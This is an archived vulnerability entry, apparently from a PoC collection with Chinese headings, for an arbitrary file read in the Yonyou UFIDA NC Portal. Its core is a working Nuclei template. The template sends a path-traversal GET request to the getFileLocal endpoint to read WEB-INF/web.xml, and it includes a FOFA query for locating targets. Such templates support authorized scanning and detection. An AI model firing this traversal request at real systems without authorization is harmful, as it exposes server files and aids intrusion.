---
title: 'yonyou-ufida-nc-lfi: UFIDA NC Portal - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: yonyou
product: yonyou ufidanc portal
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-ufida-nc-lfi.yaml
biupoc_url: https://poc.biu.life/ti/AgRzdQ_Yah9LNaf2SB5_CwXWbHZfDL2scRpjoIoAgn-gz0Y8uN6WK_LgkJlkNxSsgM5bLVAvT8AxPFUgYsFhE9AdfGWsK6Nuyin8mYeeX1tVAg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-ufida-nc-lfi.yaml
- https://s4e.io/tools/ufida-nc-portal-arbitrary-file-read
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-nc-downcourseware-file-read.yaml
---

# yonyou-ufida-nc-lfi: UFIDA NC Portal - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AgRzdQ_Yah9LNaf2SB5_CwXWbHZfDL2scRpjoIoAgn-gz0Y8uN6WK_LgkJlkNxSsgM5bLVAvT8AxPFUgYsFhE9AdfGWsK6Nuyin8mYeeX1tVAg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou ufidanc portal
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is any file reading in the getFileLocal interface of UFIDA Mobile System Management.

## PoC

```yaml
id: yonyou-ufida-nc-lfi

info:
  name: UFIDA NC Portal - Arbitrary File Read
  author: DhiyaneshDk
  severity: high
  description: |
    There is any file reading in the getFileLocal interface of UFIDA Mobile System Management.
  reference:
    - https://github.com/wy876/POC/blob/main/%E7%94%A8%E5%8F%8B%E7%A7%BB%E5%8A%A8%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86getFileLocal%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
  classification:
    cpe: cpe:2.3:a:yonyou:ufida-nc:*:*:*:*:*:*:*:*
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    vendor: yonyou
    product: ufida-nc
    fofa-query: app="用友-移动系统管理"
  tags: yonyou,ufida,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/portal/file?cmd=getFileLocal&fileid=..%2F..%2F..%2F..%2Fwebapps/nc_web/WEB-INF/web.xml"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "nc.bs.framework.server.WebApplicationStartupHook"
          - "<web-app"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100cd422e80ad9efbc452cd0492c1d0517e0af5d49794c65d1ce6b1fa299ab2845e02203791b9dd2320d0f20ce8d9a11429d1582253489a66a926ebbbbdef618e7480cb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-ufida-nc-lfi-ufida-nc-portal-arbitrary-file-read.yaml`](../../pocs/2025/2025_yonyou-ufida-nc-lfi-ufida-nc-portal-arbitrary-file-read.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-ufida-nc-lfi.yaml
- https://s4e.io/tools/ufida-nc-portal-arbitrary-file-read
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-nc-downcourseware-file-read.yaml
